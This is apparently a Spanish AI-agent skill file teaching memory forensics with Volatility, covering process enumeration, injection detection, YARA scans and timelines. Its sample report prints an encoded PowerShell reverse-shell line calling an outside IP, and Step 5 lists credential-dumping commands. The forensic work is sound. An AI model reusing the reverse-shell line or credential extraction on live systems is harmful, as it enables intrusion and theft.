---
name: analizando-dumps-de-memoria-con-volatility
description: 'Analizar dumps de memoria RAM de sistemas comprometidos mediante el framework Volatility para identificar procesos maliciosos,
  código inyectado, conexiones red, módulos cargados y credenciales extraídas. Soporta Windows, Linux y macOS en informática forense
  de memoria. Activa para solicitudes relacionadas con análisis de memoria, examen de datos volátiles, detección de inyección de procesos
  o investigación de malware residente en memoria.

  '
domain: cybersecurity
subdomain: analisis-de-malware
tags:
- malware
- forense-de-memoria
- Volatility
- analisis-de-RAM
- respuesta-a-incidencias
mitre_attack:
- T1055
- T1003
- T1059
- T1620
nist_csf:
- DE.AE-02
- RS.AN-03
- ID.RA-01
- DE.CM-01
---
# Análisis de Dumps de Memoria con Volatility

## Cuándo usarlo

- Se ha capturado un dump de memoria RAM de un sistema comprometido y se necesita análisis forense para identificar artefactos maliciosos
- Detectar malware fileless que existe solo en memoria sin artefactos persistentes en disco
- Extraer claves de cifrado, contraseñas o configuraciones descifradas desde la memoria
- Identificar inyección de procesos, inyección de DLLs o hollowing de procesos en un sistema comprometido
- Analizar actividad de rootkits que se ocultan de herramientas forenses basadas en disco

**No usar** para análisis de imágenes de disco; utilizar Autopsy, FTK o Sleuth Kit para análisis forense de disco.

## Requisitos previos

- Volatility 3 instalado (`pip install volatility3`) con tablas de símbolos para el sistema operativo objetivo
- Archivo de dump de memoria adquirido del sistema objetivo (mediante WinPmem, LiME o DumpIt)
- Conocimiento de la versión del sistema operativo fuente para seleccionar correctamente el perfil/tabla de símbolos
- Espacio en disco suficiente (los dumps de memoria pueden ser de 4 a 64 GB)
- Reglas YARA para escanear memoria en busca de firmas conocidas de malware
- Utilidad Strings para extraer cadenas legibles de regiones de memoria

## Flujo de trabajo

### Paso 1: Identificar el Perfil del Dump de Memoria

Determinar el sistema operativo y versión del dump de memoria:

```bash
# Volatility 3: Automatic OS detection
vol3 -f memory.dmp windows.info

# List available plugins
vol3 -f memory.dmp --help

# If symbols are needed, download from:
# https://downloads.volatilityfoundation.org/volatility3/symbols/

# For Volatility 2 (legacy):
vol2 -f memory.dmp imageinfo
vol2 -f memory.dmp kdbgscan
```

### Paso 2: Enumerar Procesos en Ejecución

Listar todos los procesos e identificar entradas sospechosas:

```bash
# List all processes
vol3 -f memory.dmp windows.pslist

# Process tree (parent-child relationships)
vol3 -f memory.dmp windows.pstree

# Scan for hidden/unlinked processes (rootkit detection)
vol3 -f memory.dmp windows.psscan

# Compare pslist vs psscan to find hidden processes
# Processes in psscan but not pslist are potentially hidden by rootkits

# Check for process hollowing
vol3 -f memory.dmp windows.pslist --dump
# Then verify the dumped EXE matches the expected binary on disk
```

```
Suspicious Process Indicators:
â”â”â”â”â”â”â”â”â”â”â”â”â”â”â”â”â”â”â”â”â”â”â”â”â”â”â”â”
- svchost.exe not spawned by services.exe (wrong parent)
- csrss.exe/lsass.exe with unusual parent process
- Multiple instances of lsass.exe (should be only one)
- Processes with misspelled names (scvhost.exe, lssas.exe)
- cmd.exe or powershell.exe spawned by WINWORD.EXE or browser
- Processes running from unusual paths (%TEMP%, %APPDATA%)
- Processes with no parent (orphaned - parent terminated)
```

### Paso 3: Detectar Inyección de Código Malicioso

Escanear para código inyectado y hollowing de procesos:

```bash
# Detect injected code in processes (malfind)
vol3 -f memory.dmp windows.malfind

# Malfind looks for:
# - Memory regions with PAGE_EXECUTE_READWRITE protection
# - Memory regions containing PE headers (MZ/PE signature)
# - VAD (Virtual Address Descriptor) anomalies

# Dump injected memory regions for analysis
vol3 -f memory.dmp windows.malfind --dump --pid 2184

# List loaded DLLs per process
vol3 -f memory.dmp windows.dlllist --pid 2184

# Detect hollowed processes by comparing mapped image to disk
vol3 -f memory.dmp windows.hollowfind

# Scan for loaded drivers (potential rootkit drivers)
vol3 -f memory.dmp windows.driverscan

# List kernel modules
vol3 -f memory.dmp windows.modules
```

### Paso 4: Analizar Conexiones Red

Extraer conexiones red activas y cerradas:

```bash
# List all network connections (active and listening)
vol3 -f memory.dmp windows.netscan

# Output columns: Offset, Protocol, LocalAddr, LocalPort, ForeignAddr, ForeignPort, State, PID, Owner

# Filter for established connections to external IPs
vol3 -f memory.dmp windows.netscan | grep ESTABLISHED

# For older Windows (XP/2003):
vol3 -f memory.dmp windows.netstat

# Cross-reference PIDs with process list
# Suspicious: svchost.exe connected to external IP on non-standard port
# Suspicious: notepad.exe or calc.exe with network connections
```

### Paso 5: Extraer Artefactos y Credenciales

Recuperar datos sensibles desde la memoria:

```bash
# Dump process memory for a specific PID
vol3 -f memory.dmp windows.memmap --dump --pid 2184

# Extract command-line history
vol3 -f memory.dmp windows.cmdline

# Extract environment variables
vol3 -f memory.dmp windows.envars --pid 2184

# Registry analysis (extract Run keys for persistence)
vol3 -f memory.dmp windows.registry.printkey \
  --key "Software\Microsoft\Windows\CurrentVersion\Run"

# Extract hashed/cached credentials
vol3 -f memory.dmp windows.hashdump
vol3 -f memory.dmp windows.cachedump
vol3 -f memory.dmp windows.lsadump

# Extract clipboard contents
vol3 -f memory.dmp windows.clipboard

# File extraction from memory
vol3 -f memory.dmp windows.filescan | grep -i "payload\|malware\|suspicious"
vol3 -f memory.dmp windows.dumpfiles --virtaddr 0xFA8001234560
```

### Paso 6: Escanear Memoria con Reglas YARA

Aplicar firmas YARA para detectar malware conocido en memoria:

```bash
# Scan entire memory dump with YARA rules
vol3 -f memory.dmp yarascan.YaraScan --yara-file malware_rules.yar

# Scan specific process memory
vol3 -f memory.dmp yarascan.YaraScan --yara-file malware_rules.yar --pid 2184

# Built-in YARA scan for common patterns
vol3 -f memory.dmp yarascan.YaraScan --yara-rules "rule FindC2 { strings: \$s1 = \"gate.php\" condition: \$s1 }"

# Scan for encryption key material
vol3 -f memory.dmp yarascan.YaraScan --yara-rules "rule AES_Key { strings: \$sbox = { 63 7C 77 7B F2 6B 6F C5 } condition: \$sbox }"
```

### Paso 7: Generación de Cronología e Informe

Crear una cronología de análisis y compilar hallazgos:

```bash
# Generate comprehensive timeline
vol3 -f memory.dmp timeliner.Timeliner --output-file timeline.csv

# Timeline includes:
# - Process creation/exit times
# - Network connection timestamps
# - Registry modification times
# - File access times

# Export process list for reporting
vol3 -f memory.dmp windows.pslist --output csv > processes.csv

# Export network connections
vol3 -f memory.dmp windows.netscan --output csv > network.csv
```

## Conceptos Clave

| Término | Definición |
|---------|------------|
| **Forense de Memoria** | Análisis del contenido de la memoria volátil (RAM) para identificar procesos en ejecución, conexiones red y artefactos en memoria que pueden no existir en disco |
| **Hollowing de Procesos** | Técnica maliciosa de crear un proceso legítimo en estado suspendido, reemplazar su memoria con código malicioso y luego reanudar su ejecución |
| **Malfind** | Plugin de Volatility que detecta código inyectado al identificar regiones de memoria con permisos ejecutables y encabezados PE en VADs no imagen |
| **VAD (Virtual Address Descriptor)** | Estructura del kernel de Windows que rastrea regiones de memoria asignadas a un proceso; anomalías en los VADs indican inyección o hollowing |
| **EPROCESS** | Estructura del kernel de Windows que representa un proceso; rootkits eliminan entradas EPROCESS para ocultar procesos de herramientas estándar |
| **Escaneo de Tags de Pool** | Técnica de forense de memoria que escanea tags de objetos del pool del kernel para encontrar objetos (procesos, archivos, conexiones) incluso cuando estén desvinculados |
| **Malware Fileless** | Malware que opera completamente en memoria sin crear archivos en disco; solo detectable mediante forense de memoria |

## Herramientas y Sistemas

- **Volatility 3**: Marco abierto de forense de memoria que soporta análisis de memoria para Windows, Linux y macOS con arquitectura de plugins
- **WinPmem**: Herramienta de adquisición de memoria para sistemas Windows que crea dumps raw sin conexión para análisis
- **LiME (Linux Memory Extraeor)**: Módulo kernel cargable para capturar dumps de memoria de sistemas Linux
- **Rekall**: Marco alternativo de forense de memoria con algunas capacidades de análisis únicas (descontinuado pero aún útil)
- **MemProcFS**: Sistema de archivos de procesos en memoria que permite montar dumps de memoria como sistemas de archivos para análisis intuitivo

## Escenarios Comunes

### Escenario: Detectar Malware Fileless Después de Alerta EDR

**Contexto**: El EDR detectó actividad sospechosa de PowerShell, pero el actor del ataque limpió los artefactos en disco. Se capturó un dump de memoria antes de que el sistema se reiniciara. El análisis necesita identificar el malware, su mecanismo de persistencia y cualquier movimiento lateral.

**Enfoque**:
1. Ejecutar `windows.pstree` para identificar la cadena de procesos (¿qué proceso spawnó PowerShell?)
2. Ejecutar `windows.malfind` para detectar código inyectado en procesos en ejecución
3. Volcar la memoria del proceso sospechoso y extraer cadenas para URLs C2
4. Ejecutar `windows.netscan` para identificar conexiones red de los procesos comprometidos
5. Ejecutar `windows.cmdline` para ver qué comandos PowerShell ejecutó
6. Escanear con reglas YARA para familias conocidas de malware en la memoria del proceso volcado
7. Extraer credenciales con `hashdump` y `lsadump` para evaluar el riesgo de movimiento lateral

**Errores comunes**:
- Uso de tablas de símbolos incorrectas para la versión del sistema operativo (causa fallos de plugins o resultados incorrectos)
- No comparar la salida de `pslist` vs `psscan` (procesos ocultos por rootkits omitidos)
- Ignorar procesos legítimos que han sido inyectados (enfocarse solo en los resultados de Malfind, no solo en nombres de proceso)
- No extraer toda la memoria del proceso antes de concluir el análisis (cadenas de la región de memoria pueden revelar IOCs adicionales)

## Formato de Salida

```
MEMORY FORENSICS ANALYSIS REPORT
===================================
Dump File:        memory.dmp
Dump Size:        16 GB
OS Version:       Windows 10 21H2 (Build 19044)
Capture Tool:     WinPmem 4.0
Capture Time:     2025-09-15 14:35:00 UTC

SUSPICIOUS PROCESSES
PID   PPID  Name              Path                                    Anomaly
2184  1052  svchost.exe       C:\Users\Admin\AppData\Temp\svchost.exe Wrong path
4012  2184  powershell.exe    C:\Windows\System32\powershell.exe      Child of fake svchost
3456  4012  cmd.exe           C:\Windows\System32\cmd.exe             Spawned by PowerShell

CODE INJECTION DETECTED (malfind)
PID 852 (explorer.exe):
  Address: 0x00400000  Size: 98304  Protection: PAGE_EXECUTE_READWRITE
  Header: MZ (embedded PE detected)
  SHA-256 of dump: abc123def456...

NETWORK CONNECTIONS
PID   Process         Local           Foreign              State
2184  svchost.exe     10.1.5.42:49152 185.220.101.42:443   ESTABLISHED
4012  powershell.exe  10.1.5.42:49200 91.215.85.17:8080    ESTABLISHED

EXTRACTED CREDENTIALS
Administrator:500:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0

COMMAND LINE HISTORY
PID 4012: powershell.exe -enc JABjAGwAaQBlAG4AdAAgAD0AIABOAGUAdwAtAE8AYgBqAGUAYwB0AA==
  Decoded: $client = New-Object System.Net.Sockets.TCPClient("185.220.101.42",443)

YARA MATCHES
PID 2184: rule CobaltStrike_Beacon { matched at 0x00401200 }

TIMELINE
14:10:00  svchost.exe (PID 2184) created from C:\Users\Admin\AppData\Temp\
14:10:05  Network connection to 185.220.101.42:443 established
14:12:30  powershell.exe (PID 4012) spawned by svchost.exe
14:15:00  Code injection into explorer.exe (PID 852) detected
14:20:00  Credential dump from LSASS process
```